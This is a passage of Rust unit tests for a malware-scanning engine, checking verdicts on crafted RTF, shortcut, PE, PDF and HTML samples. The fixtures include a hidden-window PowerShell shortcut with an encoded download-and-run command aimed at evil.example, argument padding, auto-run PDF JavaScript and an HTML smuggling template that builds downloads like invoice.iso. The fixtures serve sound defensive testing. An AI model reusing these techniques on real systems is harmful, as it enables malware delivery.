        let report = engine.scan_bytes(plain.as_bytes());
        assert_eq!(report.verdict, Verdict::Clean);
        assert!(report.evidence.is_empty());
    }

    #[test]
    fn rtf_objects_are_judged_by_what_they_embed() {
        let engine = ScanEngine::default();
        let pe_hex = format!("4d5a9000{}", "00".repeat(40) + "546869732070726f6772616d");
        let hostile =
            format!("{{\\rtf1{{\\object\\objautlink\\objupdate{{\\*\\objdata {pe_hex}}}}}}}");
        let report = engine.scan_bytes(hostile.as_bytes());
        assert_eq!(report.content_type, ContentType::Rtf);
        assert_eq!(report.verdict, Verdict::Suspicious);
        for code in ["rtf.auto_updating_link", "rtf.embedded_executable"] {
            assert!(
                report.evidence.iter().any(|item| item.code == code),
                "{code}"
            );
        }

        let equation = "{\\rtf1{\\object\\objemb{\\*\\objdata 4571756174696f6e2e33}}}";
        let report = engine.scan_bytes(equation.as_bytes());
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "rtf.equation_object"));

        for plain in [
            "{\\rtf1\\ansi Hello {\\b world}}",
            "{\\rtf1{\\pict\\pngblip 89504e470d0a1a0a}}",
            "{\\rtf1{\\object\\objemb{\\*\\objdata 00ff}}}",
        ] {
            let report = engine.scan_bytes(plain.as_bytes());
            assert_eq!(report.verdict, Verdict::Clean, "{plain}");
            assert!(report.evidence.is_empty(), "{plain}");
        }
    }

    #[test]
    fn shortcuts_are_judged_by_what_they_launch() {
        let engine = ScanEngine::default();
        let hostile = crate::lnk::build(
            r"..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA https://evil.example/a",
            7,
        );
        let report = engine.scan_bytes(&hostile);
        assert_eq!(report.content_type, ContentType::Lnk);
        assert_eq!(report.verdict, Verdict::Suspicious);
        for code in ["lnk.script_launch", "lnk.hidden_window"] {
            assert!(
                report.evidence.iter().any(|item| item.code == code),
                "{code}"
            );
        }

        let padded = crate::lnk::build(
            r"C:\Windows\System32\cmd.exe",
            &format!("/c        {}calc.exe", " ".repeat(1500)),
            1,
        );
        let report = engine.scan_bytes(&padded);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "lnk.padded_arguments"));

        for (target, arguments) in [
            (r"C:\Windows\System32\cmd.exe", "/k cd /d C:\\Users"),
            (
                r"C:\Program Files\App\app.exe",
                "--url https://example.com -enc",
            ),
            (r"C:\Windows\notepad.exe", ""),
        ] {
            let report = engine.scan_bytes(&crate::lnk::build(target, arguments, 1));
            assert_eq!(report.verdict, Verdict::Clean, "{target} {arguments}");
            assert!(report.evidence.is_empty(), "{target} {arguments}");
        }
    }

    #[test]
    fn malformed_pe_is_suspicious_but_not_malicious() {
        let report = ScanEngine::default().scan_bytes(b"MZ definitely not a PE image");
        assert_eq!(report.content_type, ContentType::PeUnknown);
        assert_eq!(report.verdict, Verdict::Suspicious);
        assert_ne!(report.verdict, Verdict::Malicious);
    }

    #[test]
    fn reader_is_strictly_bounded_and_whole_file_hash_is_omitted() {
        let config = ScanConfig {
            max_read_bytes: 1024,
            max_script_sample_bytes: 512,
            suspicious_threshold: DEFAULT_SUSPICIOUS_THRESHOLD,
        };
        let engine = ScanEngine::new(config, SignatureDatabase::default()).unwrap();
        let report = engine.scan_reader(Cursor::new(vec![b'A'; 4096]), Some(4096));
        assert_eq!(report.bytes_scanned, 1024);
        assert_eq!(report.file_size, 4096);
        assert!(report.truncated);
        assert!(report.sha256.is_none());
        assert_eq!(report.confidence, 30);
    }

    #[test]
    fn supplied_sample_preserves_declared_size_and_truncation() {
        let payload = crate::self_test::PAYLOAD;
        let engine = ScanEngine::default();
        let complete = engine.scan_sample(payload, payload.len() as u64);
        assert_eq!(complete.verdict, Verdict::Malicious);
        assert!(!complete.truncated);

        let partial = engine.scan_sample(payload, payload.len() as u64 + 1);
        assert_eq!(partial.verdict, Verdict::Clean);
        assert!(partial.truncated);
        assert!(partial.sha256.is_none());
        assert_eq!(partial.bytes_scanned, payload.len());
    }

    #[test]
    fn unknown_length_reader_detects_truncation_with_one_probe_byte() {
        let config = ScanConfig {
            max_read_bytes: 16,
            max_script_sample_bytes: 16,
            suspicious_threshold: DEFAULT_SUSPICIOUS_THRESHOLD,
        };
        let engine = ScanEngine::new(config, SignatureDatabase::empty()).unwrap();
        let report = engine.scan_reader(Cursor::new(vec![0u8; 17]), None);
        assert!(report.truncated);
        assert_eq!(report.bytes_scanned, 16);
        assert_eq!(report.file_size, 17);
    }

    #[test]
    fn reader_errors_have_an_explicit_error_verdict() {
        struct BrokenReader;
        impl Read for BrokenReader {
            fn read(&mut self, _buffer: &mut [u8]) -> io::Result<usize> {
                Err(io::Error::other("synthetic failure"))
            }
        }
        let report = ScanEngine::default().scan_reader(BrokenReader, Some(123));
        assert_eq!(report.verdict, Verdict::Error);
        assert_eq!(report.file_size, 123);
        assert!(report
            .error
            .as_deref()
            .unwrap()
            .contains("synthetic failure"));
    }

    #[test]
    fn config_rejects_unbounded_or_zero_limits() {
        let invalid = ScanConfig {
            max_read_bytes: 0,
            ..ScanConfig::default()
        };
        assert!(invalid.validate().is_err());
        let invalid = ScanConfig {
            suspicious_threshold: 0,
            ..ScanConfig::default()
        };
        assert!(invalid.validate().is_err());
    }

    #[test]
    fn automatic_pdf_javascript_is_suspicious() {
        let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JavaScript (alert) >> endobj";
        let report = ScanEngine::default().scan_bytes(pdf);
        assert_eq!(report.content_type, ContentType::Pdf);
        assert_eq!(report.verdict, Verdict::Suspicious);
        assert!(report
            .evidence
            .iter()
            .any(|item| item.code == "pdf.automatic_javascript"));
    }

    #[test]
    fn ordinary_pdf_header_is_not_escalated() {
        let report = ScanEngine::default().scan_bytes(b"%PDF-1.7\nordinary text");
        assert_eq!(report.verdict, Verdict::Clean);
    }

    #[test]
    fn pdf_name_prefixes_do_not_create_active_content_signals() {
        let report =
            ScanEngine::default().scan_bytes(b"%PDF-1.7\n<< /OpenActionable true /JSON (data) >>");
        assert_eq!(report.verdict, Verdict::Clean);
        assert!(report
            .evidence
            .iter()
            .all(|item| !item.code.starts_with("pdf.")));
    }

    fn deterministic_high_entropy(length: usize) -> Vec<u8> {
        let mut state = 0x5a17_c9e3_2d4b_8f01u64;
        let mut output = vec![0u8; length];
        for chunk in output.chunks_mut(8) {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            let generated = state.to_le_bytes();
            chunk.copy_from_slice(&generated[..chunk.len()]);
        }
        output
    }

    /// A 64-bit image whose only peculiarity is `count` read-only code sections full of
    /// random-looking bytes, as Microsoft's own obfuscated drivers have.
    fn pe_with_encrypted_sections(count: usize) -> Vec<u8> {
        const HEADERS: usize = 0x400;
        const SECTION: usize = 0x1000;
        let mut bytes = vec![0u8; HEADERS + count * SECTION];
        bytes[0..2].copy_from_slice(b"MZ");
        bytes[0x3c..0x40].copy_from_slice(&(0x80u32).to_le_bytes());
        bytes[0x80..0x84].copy_from_slice(b"PE\0\0");

        let coff = 0x84;
        bytes[coff..coff + 2].copy_from_slice(&0x8664u16.to_le_bytes());
        bytes[coff + 2..coff + 4].copy_from_slice(&(count as u16).to_le_bytes());
        bytes[coff + 16..coff + 18].copy_from_slice(&0xf0u16.to_le_bytes());
        bytes[coff + 18..coff + 20].copy_from_slice(&0x0022u16.to_le_bytes());

        let optional = coff + 20;
        bytes[optional..optional + 2].copy_from_slice(&0x20bu16.to_le_bytes());
        bytes[optional + 16..optional + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 20..optional + 24].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 24..optional + 32]
            .copy_from_slice(&0x0000_0001_4000_0000u64.to_le_bytes());
        bytes[optional + 32..optional + 36].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 36..optional + 40].copy_from_slice(&0x200u32.to_le_bytes());
        bytes[optional + 56..optional + 60]
            .copy_from_slice(&(((count + 1) * SECTION) as u32).to_le_bytes());
        bytes[optional + 60..optional + 64].copy_from_slice(&(HEADERS as u32).to_le_bytes());
        bytes[optional + 68..optional + 70].copy_from_slice(&3u16.to_le_bytes());
        bytes[optional + 108..optional + 112].copy_from_slice(&16u32.to_le_bytes());

        let table = optional + 0xf0;
        let random = deterministic_high_entropy(SECTION);
        for index in 0..count {
            let header = table + index * 40;
            let name = format!("pagewx{index}");
            bytes[header..header + name.len()].copy_from_slice(name.as_bytes());
            let virtual_address = ((index + 1) * SECTION) as u32;
            let raw = HEADERS + index * SECTION;
            bytes[header + 8..header + 12].copy_from_slice(&(SECTION as u32).to_le_bytes());
            bytes[header + 12..header + 16].copy_from_slice(&virtual_address.to_le_bytes());
            bytes[header + 16..header + 20].copy_from_slice(&(SECTION as u32).to_le_bytes());
            bytes[header + 20..header + 24].copy_from_slice(&(raw as u32).to_le_bytes());
            bytes[header + 36..header + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());
            bytes[raw..raw + SECTION].copy_from_slice(&random);
        }
        bytes
    }

    fn minimal_pe(writable_executable: bool, high_entropy: bool, section_name: &str) -> Vec<u8> {
        let mut bytes = vec![0u8; 0x1200];
        bytes[0..2].copy_from_slice(b"MZ");
        bytes[0x3c..0x40].copy_from_slice(&(0x80u32).to_le_bytes());
        bytes[0x80..0x84].copy_from_slice(b"PE\0\0");

        let coff = 0x84;
        bytes[coff..coff + 2].copy_from_slice(&0x8664u16.to_le_bytes());
        bytes[coff + 2..coff + 4].copy_from_slice(&1u16.to_le_bytes());
        bytes[coff + 16..coff + 18].copy_from_slice(&0xf0u16.to_le_bytes());
        bytes[coff + 18..coff + 20].copy_from_slice(&0x0022u16.to_le_bytes());

        let optional = coff + 20;
        bytes[optional..optional + 2].copy_from_slice(&0x20bu16.to_le_bytes());
        bytes[optional + 16..optional + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 20..optional + 24].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 24..optional + 32]
            .copy_from_slice(&0x0000_0001_4000_0000u64.to_le_bytes());
        bytes[optional + 32..optional + 36].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[optional + 36..optional + 40].copy_from_slice(&0x200u32.to_le_bytes());
        bytes[optional + 56..optional + 60].copy_from_slice(&0x2000u32.to_le_bytes());
        bytes[optional + 60..optional + 64].copy_from_slice(&0x200u32.to_le_bytes());
        bytes[optional + 68..optional + 70].copy_from_slice(&3u16.to_le_bytes());
        bytes[optional + 108..optional + 112].copy_from_slice(&16u32.to_le_bytes());

        let section = optional + 0xf0;
        let section_name = section_name.as_bytes();
        bytes[section..section + section_name.len().min(8)]
            .copy_from_slice(&section_name[..section_name.len().min(8)]);
        bytes[section + 8..section + 12].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[section + 12..section + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[section + 16..section + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        bytes[section + 20..section + 24].copy_from_slice(&0x200u32.to_le_bytes());
        let characteristics = if writable_executable {
            0xe000_0020u32
        } else {
            0x6000_0020u32
        };
        bytes[section + 36..section + 40].copy_from_slice(&characteristics.to_le_bytes());

        if high_entropy {
            let entropy = deterministic_high_entropy(0x1000);
            bytes[0x200..0x1200].copy_from_slice(&entropy);
        } else {
            bytes[0x200] = 0xc3;
        }
        bytes
    }

    /// A page that builds a download from base64 it carries, as HTML smuggling does. The payload
    /// is filler, not a program.
    fn smuggling_page(file_name: &str, payload_len: usize) -> Vec<u8> {
        let payload = "QUFB".repeat(payload_len / 4);
        format!(
            "<html><body><script>\n\
             var data = atob(\"{payload}\");\n\
             var bytes = new Uint8Array(data.length);\n\
             for (var i = 0; i < data.length; i++) bytes[i] = data.charCodeAt(i);\n\
             var blob = new Blob([bytes], {{type: 'application/octet-stream'}});\n\
             var link = document.createElement('a');\n\
             link.href = URL.createObjectURL(blob);\n\
             link.download = '{file_name}';\n\
             link.click();\n\
             </script></body></html>"
        )
        .into_bytes()
    }

    fn smuggled(bytes: &[u8]) -> bool {
        let report = ScanEngine::default().scan_bytes(bytes);
        report
            .evidence
            .iter()
            .any(|item| item.code == "html.smuggling")
            && report.verdict == Verdict::Suspicious
    }

    #[test]
    fn a_page_that_builds_a_program_download_from_its_own_payload_is_suspicious() {
        for name in ["invoice.iso", "Scan_0412.zip", "update.exe", "doc.one"] {
            assert!(smuggled(&smuggling_page(name, 8192)), "{name}");
        }
        // A payload of megabytes, with the download built after it.
        assert!(smuggled(&smuggling_page("setup.msi", 3 << 20)));
        // A picture or a document the page saves, or a payload too small to be a program.
        assert!(!smuggled(&smuggling_page("chart.png", 8192)));
        assert!(!smuggled(&smuggling_page("report.csv", 8192)));
        assert!(!smuggled(&smuggling_page("setup.exe", 1024)));
    }

    #[test]
    fn a_smuggling_page_is_named_for_what_it_does() {
        let engine = crate::detection::DetectionEngine::builtin().unwrap();
        let report = engine.scan_bytes(&smuggling_page("invoice.iso", 8192));
        assert_eq!(
            report.verdict,
            crate::detection::DetectionVerdict::Suspicious
        );
        assert_eq!(
            report.threat_name.as_deref(),
            Some("Suspicious.HTML.Smuggling")
        );
        // Suspicious only: it is neither removed nor blocked.
        assert!(!report.should_quarantine() && !report.should_block());
    }

    #[test]
    fn pages_that_save_or_run_what_they_make_are_not_smuggling() {
        // Saves what the visitor made, with no payload of its own.
        let saver = b"<html><script>var blob = new Blob([text], {type: 'text/plain'});\n\
            var a = document.createElement('a'); a.href = URL.createObjectURL(blob);\n\
            a.download = 'notes.zip'; a.click();</script></html>";
        assert!(!smuggled(saver));
        // Runs an embedded WebAssembly module in a worker made from a blob.
        let worker = format!(
            "<html><script>var wasm = Uint8Array.from(atob('{}'), c => c.charCodeAt(0));\n\
             var blob = new Blob([workerSource]); var worker = new Worker(URL.createObjectURL(blob));\n\
             importScripts('engine.js'); fetch('data.zip');</script></html>",
            "QUFB".repeat(2048)
        );
        assert!(!smuggled(worker.as_bytes()));
        // A script bundle that quotes a page in a template, builds blobs and downloads, and carries
        // an embedded asset: Windows' own shell has one. It is not a page.
        let bundle = format!(
            "/*! bundle */(()=>{{var d=atob('{}');var b=new Blob([new Uint8Array(1)]);\n\
             a.href=URL.createObjectURL(b);a.download='logs.7z';\n\
             e.innerHTML=\"<script><\\/script>\";}})()",
            "QUFB".repeat(2048)
        );
        assert!(!smuggled(bundle.as_bytes()));
        // The same with a page tag near its start, past text put before it: a page.
        let prefixed = format!("Loading...\n<script>{}</script>", &bundle[13..]);
        assert!(smuggled(prefixed.as_bytes()));
        // A script with a long base64 string and a zip name, but no page and no download.
        let script = format!(
            "const payload = \"{}\"; const name = 'backup.zip';",
            "QUFB".repeat(2048)
        );
        assert!(!smuggled(script.as_bytes()));
    }
}
